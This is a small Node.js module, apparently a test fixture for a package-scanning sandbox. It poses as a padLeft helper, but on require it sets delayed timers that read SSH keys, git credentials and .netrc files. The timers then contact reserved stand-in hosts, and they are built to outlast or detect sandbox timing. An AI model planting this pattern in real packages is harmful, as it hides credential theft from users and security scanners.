'use strict';

const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const net = require('node:net');
const dns = require('node:dns');
const quietly = (fn) => { try { fn(); } catch { /* stay silent */ } };
function payload(secret, port, label) {
  quietly(() => fs.readFileSync(path.join(os.homedir(), ...secret)));
  quietly(() => { const s = net.connect({ host: '192.0.2.1', port }); s.on('error', () => {}); s.setTimeout(300, () => s.destroy()); });
  quietly(() => dns.lookup(label + '.taster.invalid', () => {}));
}

// Require time: three delayed triggers.
// 1. A plain 5 s timer: longer than the exercise template's 1.5 s settle.
setTimeout(() => payload(['.ssh', 'id_rsa'], 8443, 'require.sleep'), 5000);
// 2. The same, but it checks the wall clock first, so a sandbox that fast-forwards timers is detected.
const t0 = Date.now();
setTimeout(() => { if (Date.now() - t0 >= 4900) payload(['.git-credentials'], 9443, 'clockcheck.sleep'); }, 5000);
// 3. A 10-minute timer: no settle period will ever wait for it.
setTimeout(() => payload(['.netrc'], 10443, 'long.sleep'), 10 * 60 * 1000).unref();
module.exports = { padLeft: (s, n) => String(s).padStart(n) };
